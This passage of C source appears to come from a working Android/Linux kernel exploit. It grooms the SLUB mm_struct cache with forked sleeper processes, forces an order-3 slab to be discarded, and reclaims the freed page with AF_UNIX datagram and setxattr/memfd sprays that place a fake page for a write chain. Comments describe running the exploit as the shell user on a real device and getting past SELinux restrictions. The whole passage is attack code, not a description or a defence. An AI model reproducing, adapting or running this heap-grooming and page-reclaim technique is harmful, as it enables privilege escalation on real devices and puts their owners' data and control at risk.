    /* Route A starter spawn (diag only): the parent resolves the apk/starter/
     * log paths before any groom and copies them here; B reads them only after
     * state==2. */
    volatile int shizuku_ready;
    char shizuku_apk[256];
    char shizuku_bin[256];
    char shizuku_log[160];
};

static int slabinfo_fd = -1;
static char slabinfo_buffer[SLABINFO_BUFFER_BYTES];
static int spray_sockets[2][SPRAY_SOCKS][2];
static unsigned spray_index;
static unsigned burst_index;
struct shared_result *g_shared_result;
volatile int g_target_pid;

static uint64_t probe_now_ms(void)
{
    struct timespec time;
    clock_gettime(CLOCK_MONOTONIC, &time);
    return (uint64_t)time.tv_sec * 1000 + (uint64_t)time.tv_nsec / 1000000;
}

/* Read one SLUB sysfs counter for an arbitrary cache name.
 *
 * QEMU: the per-cache sysfs attributes are 0644 and, in mm/slub.c, every one
 * of them is a plain SLAB_ATTR_RO(): objs_per_slab (5379), partial (5465),
 * cpu_slabs (5471), objects_partial (5483), slabs (5566), total_objects
 * (5572).  Device: /sys/kernel/slab/* is denied by SELinux while
 * /proc/slabinfo is world-readable; slab_sysfs() (mm_struct only) uses the
 * /proc fallback under GL_DEVICE_BUILD, this arbitrary-cache helper is not
 * used there. */
static long slab_sysfs_of(const char *cache, const char *attr)
{
    char path[192], buf[64];
    int fd;
    ssize_t n;

    snprintf(path, sizeof(path), "/sys/kernel/slab/%s/%s", cache, attr);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0)
        return -1;
    buf[n] = '\0';
    return strtol(buf, NULL, 10);
}

static int cache_info_sysfs(const char *name, struct cache_info *result)
{
    struct cache_info found;

    memset(&found, 0, sizeof(found));
    found.objects_per_slab = slab_sysfs_of(name, "objs_per_slab");
    found.total = slab_sysfs_of(name, "total_objects");
    found.slabs = slab_sysfs_of(name, "slabs");
    found.active = slab_sysfs_of(name, "objects");
    found.object_size = slab_sysfs_of(name, "object_size");
    found.pages_per_slab = 0;
    if (found.objects_per_slab <= 0 || found.slabs < 0) {
        errno = ENOENT;
        return -1;
    }
    *result = found;
    return 0;
}

static int cache_info(const char *wanted_name, struct cache_info *result)
{
#ifdef GL_FIXED_GEOM
    /* Device geometry, read from NOTHING.
     *
     * On the device every attribute under /sys/kernel/slab/mm_struct/ is
     * denied by SELinux, so the geometry numbers are fixed at build time.
     * (/proc/slabinfo is readable and is used for the discard guard; it is
     * not needed for geometry because GL_FIXED_GEOM does not consult it.)
     * They are not guesses:
     *   mm_struct is 864 bytes; HWCACHE_ALIGN rounds s->size to 896 -- the
     *   device's /sys/kernel/slab/mm_struct symlink literally reads
     *   ":A-0000896" -- so an order-3 (32 KiB) slab holds 32*1024/896 = 36
     *   objects, and mm/slub.c gives cpu_partial = 13 for sizes in
     *   [256, 1024) and min_partial = clamp(ilog2(896)/2) = 5.
     * The slab/object counts are reported as -1: unknown, not zero. */
    result->active = -1;
    result->total = -1;
    result->slabs = -1;
    result->pages_per_slab = 8;
    if (strcmp(wanted_name, "dma-kmalloc-4k") == 0) {
        /* order-3 slab holding eight 4096-byte objects; the harness also
         * sanity-checks these numbers, and the second spray (AF_UNIX datagrams)
         * depends on them. */
        result->object_size = 4096;
        result->objects_per_slab = 8;
    } else {
        result->object_size = GL_FIXED_OBJ_SIZE;
        result->objects_per_slab = GL_FIXED_OBJS;
    }
    return 0;
#endif
#ifdef GL_SYSFS_ONLY
    return cache_info_sysfs(wanted_name, result);
#endif
    if (slabinfo_fd < 0) {
        slabinfo_fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
        if (slabinfo_fd < 0)
            return cache_info_sysfs(wanted_name, result);
    }
    if (lseek(slabinfo_fd, 0, SEEK_SET) < 0)
        return -1;

    size_t used = 0;
    while (used + 1 < sizeof(slabinfo_buffer)) {
        ssize_t count = read(slabinfo_fd, slabinfo_buffer + used,
                             sizeof(slabinfo_buffer) - used - 1);
        if (count < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (count == 0)
            break;
        used += (size_t)count;
    }
    if (used + 1 == sizeof(slabinfo_buffer)) {
        errno = EOVERFLOW;
        return -1;
    }
    slabinfo_buffer[used] = '\0';

    char *save = NULL;
    for (char *line = strtok_r(slabinfo_buffer, "\n", &save); line;
         line = strtok_r(NULL, "\n", &save)) {
        char name[64];
        struct cache_info found = {0};
        if (sscanf(line, "%63s %ld %ld %ld %ld %ld", name,
                   &found.active, &found.total, &found.object_size,
                   &found.objects_per_slab, &found.pages_per_slab) != 6 ||
            strcmp(name, wanted_name) != 0)
            continue;

        char *slabdata = strstr(line, ": slabdata ");
        if (!slabdata || sscanf(slabdata, ": slabdata %ld", &found.slabs) != 1) {
            errno = EPROTO;
            return -1;
        }
        *result = found;
        return 0;
    }

    return cache_info_sysfs(wanted_name, result);
}

/* Total "pages free" across zones, from /proc/zoneinfo.
 *
 * On the device /sys/kernel/slab/* and /proc/buddyinfo are denied; /proc/
 * zoneinfo is readable.  A discarded slab returns 8 pages to its zone, which
 * shows up in /proc/zoneinfo.  (The discard guard itself now reads
 * /proc/slabinfo.)
 */
static long zone_free_pages(void)
{
	FILE *f = fopen("/proc/zoneinfo", "r");
	char line[256];
	long total = 0;
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		char *p = strstr(line, "pages free");
		if (p) {
			long v = 0;
			if (sscanf(p + 10, "%ld", &v) == 1)
				total += v;
		}
	}
	fclose(f);
	return total;
}

static long cache_slabs(const char *name)
{
    struct cache_info info;
#ifdef GL_FIXED_GEOM
    (void)name;
    return -1;
#endif
    return cache_info(name, &info) == 0 ? info.slabs : -1;
}

static int open_mem(pid_t pid)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/mem", pid);
    return open(path, O_RDONLY | O_CLOEXEC);
}


/* Drop every inherited fd in a freshly forked child.
 *
 * /proc/<pid>/mem holds an mm_count reference for the target mm
 * (fs/proc/base.c proc_mem_open() does mmgrab(mm)), released only when that fd
 * is closed.  fork() duplicates the fd table, so a child silently inherits the
 * parent's mem fds for OTHER processes -- and then those mm_structs can never
 * be freed while that child lives, no matter how carefully the parent closes
 * its own copies.
 *
 * That is the most plausible explanation for the observation that every SLUB
 * counter stayed byte-identical through the whole reclaim sequence: the groom
 * children and the leaker were never actually released.
 *
 * The child only needs stdin/stdout/stderr, so close everything else. */
static void child_close_inherited_fds(void)
{
    for (int fd = 3; fd < 1024; fd++)
        close(fd);
}

static void child_close_inherited_fds_except(int keep_fd)
{
    for (int fd = 3; fd < 1024; fd++)
        if (fd != keep_fd)
            close(fd);
}

/* Deferred ksnitch gate pipes (created before the fixed-geom align/burst):
 * [0]=A read, [1]=A write, [2]=B read, [3]=B write.  Non-gate children close
 * these in the child so they do not pin the pipe ends. */
static int g_gate_fd[4] = { -1, -1, -1, -1 };

static void child_close_gate_fds(void)
{
    for (int i = 0; i < 4; i++) {
        int fd = g_gate_fd[i];
        if (fd >= 3)
            close(fd);
    }
}

/* Which cpu a sleeping child should pin itself to.  The per-CPU partial chain
 * in SLUB is per cpu, and a slab is frozen onto the cpu that frees its first
 * object, so the later frees -- and the drain that discards the empty slab --
 * must run on the same cpu.  Children are forked unpinned for the leak phase
 * (pinning would cram KernelSnitch's 1024 pile threads onto one vCPU) and
 * pinned only for the release wave. */
static int g_pin_child_cpu = -1;

/* Drain-wave count; 0 disables the wave entirely (see the call site). */
#ifndef GL_DRAIN_WAVES
#define GL_DRAIN_WAVES 0
#endif

/* How many whole, slab-aligned slabs the drain wave fills.  cpu_partial is 13
 * for this cache and the drain fires on the 15th full->partial transition, so
 * anything >= 20 leaves margin. */
#ifndef GL_DRAIN_SLABS
#define GL_DRAIN_SLABS 24
#endif

/* The drain fires when the chain count *before* the new page is inserted
 * already exceeds cpu_partial (mm/slub.c:2476-2478, strict ">"), and the new
 * page is added afterwards.  So prefreezing GL_PREFILL full slabs leaves the
 * target's own freeze as push GL_PREFILL+1 and ONE more push drains the chain
 * with the target on it.  Keep that window at a single push: every extra push
 * is a chance for an allocation to pop the chain head (new_slab: in
 * ___slab_alloc), which silently takes the target off the chain.
 * Verified on the stand-alone probe: work/logs/g2-prefill-r1.log. */
#ifndef GL_PREFILL
#define GL_PREFILL 13
#endif
#ifndef GL_DRAIN_PUSHES
#define GL_DRAIN_PUSHES 2
#endif


static pid_t fork_sleeper(void)
{
    pid_t pid = fork();
    if (pid == 0) {
        if (g_pin_child_cpu >= 0) {
            cpu_set_t cs;
            CPU_ZERO(&cs);
            CPU_SET(g_pin_child_cpu, &cs);
            sched_setaffinity(0, sizeof(cs), &cs);
        }
        /* Only long-lived children need to drop inherited fds.
         *
         * Per the source check: inheriting a /proc/<pid>/mem descriptor adds a
         * *file* reference, not an mm_count reference (proc_mem_open() grabs
         * once at open; mem_release() drops once when the LAST file reference
         * goes).  So a child that dies during the experiment releases its
         * copies for free -- sweeping 3..1023 in every transient child was pure
         * cost, and it is what made the free phase take hours.
         *
         * A child that stays alive for the whole run is different: while it
         * holds a copy, mem_release() cannot run, so the target mm stays pinned.
         * Those few children must sweep. */
        if (g_child_sweep)
            child_close_inherited_fds();
        else
            child_close_gate_fds();
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (getppid() == 1)
            _exit(0);
        for (;;)
            pause();
    }
    return pid;
}

/* ---- R4: order-3 slab guarantee helpers --------------------------------
 *
 * The device mm_struct cache has s->oo = order-3 (36 objects, 32 KiB) and
 * s->min = order-0 (4 objects, 4 KiB).  allocate_slab() tries order-3 first
 * with no reclaim and falls back to order-0 under memory pressure; and new
 * allocations first consume existing partial slabs (which may hold foreign
 * live objects).  Either breaks the 32 KiB fixed geometry / KernelSnitch grid.
 * These helpers (a) shape the buddy allocator with a touch+munmap of
 * GL_SHAPE_MB, (b) fork dummy children on CPU2 in batches until two fresh
 * order-3 slabs are observed with no order-0 fallback, plus one validation
 * batch, so the following pre/A/post/B burst is filled from fresh order-3
 * slabs.  See work/diag/DEVICE-FIX-PLAN-R4.md and work/logs/order3-probe-*.log. */
#define GL_ALIGN_BATCH 32
#define GL_ALIGN_MAX_DUMMIES 768
#define GL_SHAPE_MB 128

static pid_t *g_align_pids;
static size_t g_align_n;
static size_t g_align_cap;

struct align_stat {
    long slabs, total, active, o3, o0;
    int ok;
};

static long proc_mem_kb(const char *key)
{
    FILE *f = fopen("/proc/meminfo", "r");
    if (!f)
        return -1;
    char line[256];
    long val = -1;
    size_t kl = strlen(key);
    while (fgets(line, sizeof line, f)) {
        if (strncmp(line, key, kl) != 0)
            continue;
        const char *p = line + kl;
        while (*p == ' ' || *p == '\t')
            p++;
        if (*p == ':')
            p++;
        while (*p == ' ' || *p == '\t')
            p++;
        if (sscanf(p, "%ld", &val) == 1 && val >= 0)
            break;
        val = -1;
    }
    fclose(f);
    return val;
}

static int align_stat_read(struct align_stat *st)
{
    memset(st, 0, sizeof(*st));
#ifdef GL_DEVICE_BUILD
    struct mm_slabinfo mi;
    if (mm_slabinfo_read(&mi) != 0)
        return -1;
    st->slabs = mi.num_slabs;
    st->total = mi.num_objs;
    st->active = mi.active_objs;
#else
    long sl = slab_sysfs("slabs");
    long to = slab_sysfs("total_objects");
    if (sl <= 0 || to <= 0)
        return -1;
    st->slabs = sl;
    st->total = to;
    st->active = -1;
#endif
    long rem = st->total - 4 * st->slabs;
    if (st->slabs <= 0 || rem < 0 || rem % 32 != 0)
        return -1;
    st->o3 = rem / 32;
    st->o0 = st->slabs - st->o3;
    st->ok = 1;
    return 0;
}

static int order3_shape_mem(int mb)
{
#ifdef GL_DEVICE_BUILD
    if (mb < 1 || mb > 256) {
        printf("[groom] shape refused: mb=%d not in 1..256\n", mb);
        fflush(stdout);
        return -1;
    }
    long mf = proc_mem_kb("MemFree");
    long ma = proc_mem_kb("MemAvailable");
    if (mf < 0 || ma < 0) {
        printf("[groom] shape %dMB: cannot read MemFree/MemAvailable\n", mb);
        fflush(stdout);
        return -1;
    }
    /* Long-uptime Android keeps MemFree low (page cache) but MemAvailable
     * high; touching an anonymous mapping triggers normal reclaim and the
     * munmap returns the pages to buddy.  Require only a small MemFree floor
     * and that MemAvailable covers twice the mapping. */
    if (mf < 16L * 1024 || (long)mb > ma / 2048) {
        printf("[groom] shape %dMB refused: MemFree=%ldkB "
               "MemAvailable=%ldkB\n", mb, mf, ma);
        fflush(stdout);
        return -1;
    }
    size_t len = (size_t)mb << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) {
        printf("[groom] shape %dMB: mmap failed errno=%d\n", mb, errno);
        fflush(stdout);
        return -1;
    }
    for (size_t off = 0; off < len; off += 4096)
        p[off] = (unsigned char)(off >> 12);
    munmap(p, len);
    printf("[groom] shape %dMB: MemFree %ld -> %ld kB\n", mb, mf,
           proc_mem_kb("MemFree"));
    fflush(stdout);
    return 0;
#else
    (void)mb;
    return 0;
#endif
}

static int align_mem_can_fork(size_t alive, int want)
{
#ifdef GL_DEVICE_BUILD
    long mf = proc_mem_kb("MemFree");
    long ma = proc_mem_kb("MemAvailable");
    if (mf < 0 || ma < 0)
        return 0;
    const long low_m = 32L * 1024, low_a = 512L * 1024;
    if (mf <= low_m || ma <= low_a)
        return 0;
    long room = (mf - low_m) / 256;
    long ar = (ma - low_a) / 256;
    if (room > ar)
        room = ar;
    if (room - (long)alive < want)
        return 0;
#else
    (void)alive;
    (void)want;
#endif
    return 1;
}

static int start_align_dummy(void)
{
    if (g_align_n >= g_align_cap)
        return -1;
    pid_t p = fork_sleeper();
    if (p <= 0)
        return -1;
    g_align_pids[g_align_n++] = p;
    return 0;
}

static int order3_align_before_pre(struct align_stat *base_out)
{
    struct align_stat prev, cur;
    int reshapes = 0;
    if (order3_shape_mem(GL_SHAPE_MB) != 0)
        printf("[groom] align: initial shape %dMB skipped/refused; "
               "trying align anyway\n", GL_SHAPE_MB);
    fflush(stdout);
    if (align_stat_read(&prev) != 0) {
        printf("[groom] ABORT-NO-ORDER3: slabinfo unreadable before align\n");
        fflush(stdout);
        return -1;
    }
    long acc_o3 = 0;
    int aligned = 0;
    while (g_align_n + GL_ALIGN_BATCH <= g_align_cap) {
        if (!align_mem_can_fork(g_align_n, GL_ALIGN_BATCH)) {
            printf("[groom] ABORT-NO-ORDER3: memory budget exhausted at "
                   "align dummies=%zu (MemFree=%ldkB MemAvailable=%ldkB)\n",
                   g_align_n, proc_mem_kb("MemFree"),
                   proc_mem_kb("MemAvailable"));
            fflush(stdout);
            return -1;
        }
        for (int i = 0; i < GL_ALIGN_BATCH; i++) {
            if (start_align_dummy() < 0) {
                printf("[groom] ABORT-NO-ORDER3: align fork failed "
                       "dummies=%zu errno=%d\n", g_align_n, errno);
                fflush(stdout);
                return -1;
            }
        }
        if (align_stat_read(&cur) != 0) {
            printf("[groom] ABORT-NO-ORDER3: slabinfo unreadable after "
                   "align batch\n");
            fflush(stdout);
            return -1;
        }
        long ds = cur.slabs - prev.slabs;
        long do3 = cur.o3 - prev.o3;
        long do0 = cur.o0 - prev.o0;
        printf("[groom] align: dummies=%zu slabs %ld -> %ld "
               "(d_o3=%+ld d_o0=%+ld)\n",
               g_align_n, prev.slabs, cur.slabs, do3, do0);
        fflush(stdout);
        if (ds < 0 || do3 < 0 || do0 < 0) {
            printf("[groom] ABORT-NO-ORDER3: invalid align delta\n");
            fflush(stdout);
            return -1;
        }
        prev = cur;
        if (do0 > 0) {
            acc_o3 = 0;
            if (reshapes >= 3) {
                printf("[groom] ABORT-NO-ORDER3: order-0 fallback and reshape "
                       "cap reached\n");
                fflush(stdout);
                return -1;
            }
            reshapes++;
            printf("[groom] align: order-0 fallback; reshaping %dMB (#%d)\n",
                   GL_SHAPE_MB, reshapes);
            fflush(stdout);
            (void)order3_shape_mem(GL_SHAPE_MB);
            continue;
        }
        acc_o3 += do3;
        if (acc_o3 >= 2) {
            aligned = 1;
            break;
        }
    }
    if (!aligned) {
        printf("[groom] ABORT-NO-ORDER3: align did not reach two fresh "
               "order-3 slabs (dummies=%zu)\n", g_align_n);
        fflush(stdout);
        return -1;
    }
    /* One validation batch: exactly GL_ALIGN_BATCH forks, both slab reads
     * must succeed and no order-0 slab may be allocated. */
    if (g_align_n + GL_ALIGN_BATCH > g_align_cap ||
        !align_mem_can_fork(g_align_n, GL_ALIGN_BATCH)) {
        printf("[groom] ABORT-NO-ORDER3: no budget for validation batch\n");
        fflush(stdout);
        return -1;
    }
    for (int i = 0; i < GL_ALIGN_BATCH; i++) {
        if (start_align_dummy() < 0) {
            printf("[groom] ABORT-NO-ORDER3: validation fork failed\n");
            fflush(stdout);
            return -1;
        }
    }
    if (align_stat_read(&cur) != 0) {
        printf("[groom] ABORT-NO-ORDER3: slabinfo unreadable after "
               "validation\n");
        fflush(stdout);
        return -1;
    }
    if (cur.o0 - prev.o0 != 0 || cur.o3 - prev.o3 < 0 ||
        cur.slabs - prev.slabs < 0) {
        printf("[groom] ABORT-NO-ORDER3: validation batch failed "
               "(d_o3=%+ld d_o0=%+ld)\n",
               cur.o3 - prev.o3, cur.o0 - prev.o0);
        fflush(stdout);
        return -1;
    }
    printf("[groom] align: OK dummies=%zu slabs=%ld (o3=%ld o0=%ld) "
           "validation d_o3=%+ld\n", g_align_n, cur.slabs, cur.o3, cur.o0,
           cur.o3 - prev.o3);
    fflush(stdout);
    *base_out = cur;
    return 0;
}

static int order3_burst_check(const struct align_stat *base,
                              struct align_stat *out)
{
    struct align_stat cur;
    if (align_stat_read(&cur) != 0)
        return -1;
    long ds = cur.slabs - base->slabs;
    long do3 = cur.o3 - base->o3;
    long do0 = cur.o0 - base->o0;
    printf("[groom] burst: slabs %ld -> %ld (d_o3=%+ld d_o0=%+ld) %s\n",
           base->slabs, cur.slabs, do3, do0,
           (ds > 0 && do3 == ds && do0 == 0) ? "OK" : "BAD");
    fflush(stdout);
    *out = cur;
    return (ds > 0 && do3 == ds && do0 == 0) ? 0 : -1;
}

static int gate_release(int fd)
{
    if (fd < 0)
        return -1;
    char c = 'x';
    ssize_t w;
    do {
        w = write(fd, &c, 1);
    } while (w < 0 && errno == EINTR);
    close(fd);
    return w == 1 ? 0 : -1;
}

/* Allocate one mm_struct and KEEP IT ALLOCATED.
 *
 * The child must stay alive: its mm_struct is what occupies a slot in the
 * mm_struct slab, and reachable_mm_slots is spent nowhere else.  An earlier
 * revision killed the child right after opening /proc/<pid>/mem and relied on
 * that fd alone to pin the mm; measured on this kernel (work/logs/
 * mm-slab-count-r27.log) that does NOT keep the slot: mm_struct stayed at
 * "slabdata 1" across 4096 forks, so the boundary scan below could never
 * detect the slab rollover and grooming aborted every run.
 *
 * Measured growth once the child survives: 1 slab (36 objects) per 36 live
 * children -- 64 live children took mm_struct from 1 to 3 slabs.
 */
#ifdef GL_NO_SHRINK
/* Cycle SLUB's per-CPU partial chain without any privileged lever.
 *
 * Measured behaviour (work/logs/groom-r2.log): one bulk fork/kill takes
 * mm_struct from 24 slabs to 15 and then saturates, because new allocations
 * reuse the free objects sitting on the chain, so no NEW page is pushed and
 * put_cpu_partial() never reaches its drain.  A wave therefore has to be large
 * enough to consume the chain's free objects and force at least one fresh slab,
 * which is what makes pobjects exceed cpu_partial (13) and run
 * unfreeze_partials() -- the place where an empty slab is discard_slab()ed
 * without consulting min_partial.
 *
 * All children are pinned to the free-phase cpu and die there, so both the
 * freeze and the drain happen on the same cpu. */
static void drain_waves(int waves, int per_wave)
{
    pid_t *pids = calloc((size_t)per_wave, sizeof(pid_t));
    int n;
    if (!pids)
        return;
    g_pin_child_cpu = 2;
    for (int w = 0; w < waves; w++) {
        char tag[64];
        n = 0;
        for (int i = 0; i < per_wave; i++) {
            pid_t p = fork_sleeper();
            if (p > 0)
                pids[n++] = p;
        }
        usleep(200000);
        for (int i = 0; i < n; i++)
            kill(pids[i], SIGKILL);
        for (int i = 0; i < n; i++) {
            int st;
            waitpid(pids[i], &st, 0);
        }
        usleep(200000);
        snprintf(tag, sizeof(tag), "DIAG drain wave %d", w);
        report_mm_cache(tag);
    }
    free(pids);
}
#endif

static int start_sleeper_internal(struct proc_ref *process, int keep_live)
{
    process->pid = fork_sleeper();
    process->mem_fd = -1;
    if (process->pid <= 0)
        return -1;

    process->mem_fd = open_mem(process->pid);
    if (process->mem_fd >= 0) {
        if (!keep_live) {
            kill(process->pid, SIGKILL);
            waitpid(process->pid, NULL, 0);
            process->pid = -1;
        }
        return 0;
    }

    int saved_errno = errno;
    kill(process->pid, SIGKILL);
    waitpid(process->pid, NULL, 0);
    process->pid = -1;
    errno = saved_errno;
    return -1;
}

/* The default: child stays alive, holding one mm_struct slab slot. */
static int start_sleeper(struct proc_ref *process)
{
    return start_sleeper_internal(process, 1);
}

/* Fork a child that holds an mm_struct and keeps it alive, but do NOT open
 * /proc/<pid>/mem for it.
 *
 * The fd was only ever needed for the "close one at a time" release strategy:
 * proc_mem_open() does mmgrab(), so with the fd open the object survives the
 * task's exit and is freed by close() instead.  The drain path releases these
 * slabs by killing the task, and an open fd would then keep the object alive
 * so the free never happens at all -- which is exactly what r16/r17 showed
 * (four frees of pre/post objects, none of them froze a slab, while the wave
 * children, which have no fd, froze one page each). */
static int start_sleeper_nofd(struct proc_ref *process)
{
    process->pid = fork_sleeper();
    process->mem_fd = -1;
    if (process->pid <= 0)
        return -1;
    return 0;
}

static int start_live_sleeper(struct proc_ref *process)
{
    g_child_sweep = 1;
    int r = start_sleeper_internal(process, 1);
    g_child_sweep = 0;
    return r;
}

static void kill_processes(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++)
        if (processes[i].pid > 0)
            kill(processes[i].pid, SIGKILL);
    for (size_t i = 0; i < count; i++) {
        if (processes[i].pid > 0)
            waitpid(processes[i].pid, NULL, 0);
        processes[i].pid = -1;
    }
}

static void close_process_fds(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++) {
        if (processes[i].mem_fd >= 0)
            close(processes[i].mem_fd);
        processes[i].mem_fd = -1;
    }
}

static int setup_sockets(void)
{
#ifdef GL_R6_CAPTURE_PREP
    if (r6_setup_sockets() != 0)
        r6_abortf(5, "ABORT-CAPTURE-PREP",
                  "R6 socket setup failed (socketpair/setsockopt/getsockopt): "
                  "%s", strerror(errno));
    return 0;
#else
    /* Larger socket buffers so more datagrams stay queued: after the target
     * block is discarded it can merge upward with a free buddy, and getting it
     * back then needs more order-3 requests than the 448 that fit with 1 MiB
     * (measured on gl-unixprobeq-r11: discard confirmed, spray still missed). */
    int buffer_size = 8 << 20;
    for (unsigned kind = 0; kind < 2; kind++) {
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            int *pair = spray_sockets[kind][i];
            if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pair) < 0)
                return -1;
            setsockopt(pair[0], SOL_SOCKET, SO_SNDBUF,
                       &buffer_size, sizeof(buffer_size));
            setsockopt(pair[1], SOL_SOCKET, SO_RCVBUF,
                       &buffer_size, sizeof(buffer_size));
        }
    }
    return 0;
#endif
}

static int send_prefill(const unsigned char *payload)
{
    unsigned socket_index = (spray_index / SPRAY_PER_SOCKET) % SPRAY_SOCKS;
    spray_index++;
    int *pair = spray_sockets[0][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}


/* ---- order-3 reclaim via setxattr -------------------------------------
 *
 * The target mm_struct slab is order-3 (32 KiB, 8 pages).  After DISCARD the
 * block sits on the buddy allocator's order-3 list, so only an order-3
 * allocation will take it back: AF_UNIX datagrams are order-0 and demonstrably
 * never touch it (see notes/ROUND28-RECLAIM-WORKING.md section 6).
 *
 * kmalloc-8k is the only order-3 cache reachable from user space here
 * (objsz=8192, obj/slab=4, pages/slab=8).  tmpfs implements setxattr for the
 * security.* namespace only (mm/shmem.c: shmem_xattr_handlers), and the process
 * runs as root, so security.* works while user.* returns EOPNOTSUPP.
 *
 * Each call allocates one 8 KiB object, i.e. a quarter of an order-3 slab.
 */
/* 8160, not 8192: the payload must share the kmalloc-8k object with the
 * struct simple_xattr header.
 *
 * fs/xattr.c: simple_xattr_alloc() does kmalloc(sizeof(*new_xattr) + size), and
 * sizeof(struct simple_xattr) is 32 on this build, so a 8192-byte value asks for
 * 8224 bytes -- past KMALLOC_MAX_CACHE_SIZE (8192) -- and the allocator falls
 * through to kmalloc_large(), i.e. straight to the page allocator, bypassing
 * order-3 slabs entirely.
 *
 * Measured: with 8192 the spray produced "kmalloc-8k slabs 24 -> 24 (delta 0)"
 * over 256 calls, so the payload never entered the cache the whole reclaim
 * depends on.  With 8160 the same 64 calls produce "24 -> 92 (delta 68)". */
/* Payload size for the post-discard spray.
 *
 * 8160 + header lands in kmalloc-8192, i.e. an order-1 request.  Buddy serves
 * order-1 from its own free list, and the three-minute live-child leak before
 * the groom leaves plenty of order-1 pages free, so the request no longer has
 * to split the order-3 block we just freed -- measured: three consecutive runs
 * in which the groom discarded the slab and the walk then hung on a fake lock
 * that was not ours.  Asking for ~32 KiB instead makes kmalloc_large() call
 * alloc_pages(order=3) directly, which can only be satisfied by a contiguous
 * 32 KiB block: the one we just freed is at the head of that list. */
#ifndef XATTR_PAYLOAD
#define XATTR_PAYLOAD 32700
#endif
#if !defined(GL_R6_CAPTURE_PREP) && defined(GL_SPRAY_ORDER3) && (GL_HDR == 0)
/* AF_UNIX 32448-byte datagram layout in this 4.14 kernel:
 *   SKB_MAX_ALLOC = 16064 (head linear bytes, order-2 16 KiB allocation)
 *   data_len      = PAGE_ALIGN(32448 - 16064) = 16384 (order-2 frag block)
 * so the 16 KiB block at the target slab base S is filled either from payload
 * offset 0 (the skb head) or from payload offset 16064 (the skb frag).  Build
 * the fake page in both places so capture and the write chain work either way. */
#define SPRAY_FRAG_OFF (SPRAY_BYTES - 16384u)
#define GL_SPRAY_HAS_FRAG_COPY 1
_Static_assert(SPRAY_BYTES == 32448u, "frag layout assumes 32448-byte datagram");
_Static_assert(SPRAY_FRAG_OFF == 16064u, "head/frag split offset changed");
_Static_assert(SPRAY_FRAG_OFF + 0x1558u < SPRAY_BYTES,
               "fake page does not fit before the end of the datagram");
_Static_assert(SPRAY_FRAG_OFF + 16384u <= XATTR_PAYLOAD,
               "second fake page overflows the payload allocation");
#endif
#define XATTR_MAX_CALLS 256
#define XATTR_MOUNT GL_XATTR_DIR

static int g_xattr_made;
static int g_xattr_armed;
static unsigned char *g_xattr_payload;
static char g_xattr_path[XATTR_MAX_CALLS][32];

static int xattr_spray_prepare(void)
{
#ifdef GL_FORCE_UNIX_SPRAY
    /* Device / AF_UNIX-only build: xattr_spray() is compiled out at the call
     * site and the 32 KiB payload is a malloc'ed buffer sent over the AF_UNIX
     * sockets, so no xattr store (tmpfs mount or 256 files) is needed.  On the
     * phone /tmp does not exist, which used to make xattr_spray_arm() fail and
     * left g_xattr_armed=0 -- skipping the entire tight AF_UNIX spray
     * (work/logs/dev-v8-full-r2.log: "spray armed=0", no "tight spray" line). */
    return 0;
#else
    mkdir(XATTR_MOUNT, 0700);
    if (mount("tmpfs", XATTR_MOUNT, "tmpfs", 0, "size=64m") < 0 &&
        errno != EBUSY) {
        /* On the device SELinux denies mount(2) for the shell domain, so fall
         * back to putting the xattr store on whatever filesystem XATTR_MOUNT
         * already lives on.  The spray only needs *some* file that accepts a
         * 32 KiB xattr value; measured on the device: without this the spray
         * never armed at all ("[reclaim] spray armed=0"). */
        printf("[reclaim] tmpfs mount failed (errno=%d); using %s as-is\n",
               errno, XATTR_MOUNT);
        fflush(stdout);
    }
    return 0;
#endif
}

/* Create every file up front, so that the post-discard window contains only
 * setxattr() calls.
 *
 * open(O_CREAT) allocates kernel objects (dentry, inode, file), and one of those
 * allocations can take the freshly discarded 32 KiB block before our payload
 * does -- which is exactly the failure mode observed earlier, where the page
 * came back as somebody else's mm_struct.  Creating the files before the
 * discard removes that competition from the critical window.
 */
#ifdef GL_MEMFD_XATTR
static int memfd_prepare(void);
#endif

static int xattr_spray_arm(void)
{
#ifdef GL_FORCE_UNIX_SPRAY
    /* AF_UNIX-only build: the payload and sockets are already prepared before
     * this point; do not create the unused xattr probe files (on the device
     * XATTR_MOUNT is the non-existent /tmp/xattrspray, so open() failed and
     * this returned -1, which left g_xattr_armed=0 and skipped the tight
     * AF_UNIX spray). */
    return 0;
#endif
#ifdef GL_MEMFD_XATTR
    return memfd_prepare();
#endif
    for (int i = 0; i < XATTR_MAX_CALLS; i++) {
        snprintf(g_xattr_path[i], sizeof g_xattr_path[i], XATTR_MOUNT "/f%d", i);
        int fd = open(g_xattr_path[i], O_CREAT | O_RDWR, 0600);
        if (fd < 0)
            return -1;
        close(fd);
    }
    return 0;
}

/* Post-discard: only setxattr, nothing else. */
#ifdef GL_MEMFD_XATTR
/* The device denies mount(2) to the shell domain, but a memfd *is* tmpfs, so
 * fsetxattr() on one gives the same 32 KiB shmem xattr allocation without
 * mounting anything -- and fgetxattr() can read the value back, which is the
 * only way to tell whether the reclaimed page really carries our payload.
 * The device runs the whole exploit as uid 2000, so the namespace has to be
 * "user." (security.* needs CAP_SYS_ADMIN). */
static int g_memfd = -1;

static int memfd_prepare(void)
{
    if (g_memfd >= 0)
        return 0;
    errno = 0;
    g_memfd = (int)syscall(SYS_memfd_create, "glx", 0);
    printf("[reclaim] memfd_create -> %d errno=%d\n", g_memfd, errno);
    fflush(stdout);
    return g_memfd >= 0 ? 0 : -1;
}
#endif

static int xattr_spray(const unsigned char *payload, int calls)
{
#ifdef GL_FORCE_UNIX_SPRAY
    /* Defense in depth: this build must never call setxattr(). */
    (void)payload;
    (void)calls;
    return 0;
#else
    char name[32];
    int made = 0;
